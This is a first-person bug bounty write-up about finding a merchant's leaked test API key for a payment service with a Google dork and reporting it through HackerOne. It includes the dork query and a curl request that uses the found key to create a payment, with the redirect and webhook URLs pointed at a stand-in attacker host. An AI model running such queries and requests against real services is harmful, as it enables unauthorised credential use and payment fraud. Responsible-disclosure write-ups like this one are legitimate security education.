# How I Earned My First $50 Bug Bounty with a Google Dork and a Test Key

- **Source URL:** https://medium.com/@cybertechajju/how-i-earned-my-first-50-bug-bounty-with-a-google-dork-and-a-test-key-a3e6290db694?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260213124503/https://medium.com/@cybertechajju/how-i-earned-my-first-50-bug-bounty-with-a-google-dork-and-a-test-key-a3e6290db694
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9775 (id 9775)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 🧠💸 How I Earned My First $50 Bug Bounty with a Google Dork and a Test Key

*By CyberTechAjju | Keep Learning, Keep Hacking*

“Every ethical hacker remembers their first bounty. It’s not about the money — it’s about the **proof** that you’re on the right path. Here’s my story, from a random Google search to earning my first $50.”


## 🔍 Chapter 1: From Dorking to Discovery

It was just another late night in my setup — headphones on, browser tabs open, tea in one hand, and curiosity in the other.

I wasn’t expecting to find gold. I was simply playing with Google Dorks, trying to understand how developers accidentally expose sensitive data online.

Then suddenly — **Boom!**

One dork struck gold:

**site:target.org intext:"test_" + intext:"api key"**
👀 I clicked one of the results and landed on a public HTML-to-PHP code conversion page. And there it was:

One of my dorks led me to a public page on a code conversion site:*https://codebeautify.org/html-to-php-converter/\*\*\*\*\**

**test_*****3D28GakPDJ3vt3nuEDF**
**A live Target test API key**, left out in the open like a samosa in a food court. 🫣

## 🧪 Chapter 2: Proof-of-Concept (a.k.a. My “Can I Actually Use This?” Moment)

I didn’t jump straight into exploitation — I know the rules of responsible disclosure. But I had to validate whether this key was actually working or just a dead string.

So I prepped a basic `curl` request:

**curl -X POST https://*****.com/v2/payments \
-H "Authorization: Bearer test_*****" \
-H "Content-Type: application/json" \
-d '{
  "amount": { "currency": "EUR", "value": "1000.00" },
  "description": "Test payment",
  "redirectUrl": "https://attacker.com",
  "webhookUrl": "https://attacker.com/hook"
}'**
😱 It worked!

This meant anyone could:

- Create **fake test transactions**
- Redirect users to **malicious sites**
- Spoof **webhook calls**
- And maybe even exploit merchants using weak validation logic

I knew this wasn’t just a cosmetic issue — this was a potential phishing and fraud vector.

## ✉️ Chapter 3: Reporting Like a Responsible N00b

With my heart racing and VS Code open, I wrote a full disclosure to the **Mollie security team** via HackerOne.

I clearly explained:

- Where I found the key (without touching any real user data)
- How it could be used to generate malicious payments
- What the potential business risks were

Their first response?

*“Thanks for your report. The test API key belongs to a merchant, not Mollie itself. It only allows test payments, and there’s no access to real user data.”*


*Oof*. I thought my bounty dream just died.

## 💡 Chapter 4: The Twist

A few days later…

📬 Notification: **“Status changed to RESOLVED.”**

📬 Second Notification: **“$50 bounty awarded to @cybertechajju.”**

🥳 AYYYYYYYYYY!

I jumped off my chair, ran to the kitchen, and told my mom,

“Maa, bounty mili hai! Hacker ban gaya tera beta!”


And she smiled, thinking I won some cricket match. 😅

## 🍽️ Chapter 5: Celebrated Like a True Rajasthani

Forget pizza or biryani — I celebrated in style with **Daal Baati Churma**.

Because nothing hits like that buttery baati after you’ve ethically owned an API key and got paid for it. 🙌

## 🔁 Chapter 6: Key Takeaways for New Hackers

Here’s what I learned (and what you can too):

✅ **Google Dorks** can reveal more than you imagine

✅ Always think like an attacker, but act like a defender

✅ Document everything with clarity and evidence

✅ Respect disclosure programs — they *do* appreciate effort

✅ Even a “test key” can have real-world implications

## 📣 Final Words (Motivation Mode: ON)

That $50 bounty wasn’t about the money — it was about the **mindset**.

It told me I had what it takes: curiosity, patience, and responsibility.

So if you’re just starting out:

*Start small. Stay sharp. Respect the rules. Celebrate every win. And most importantly…*


— Ajay Kumar Meena (aka CyberTechAjju) 🧑💻

## 💬 Want the TL;DR?

*I found a test API key using Google. Verified its impact ethically. Reported it via HackerOne. Got my first $50. Ate daal baati. And now I’m hooked for life. 😎*
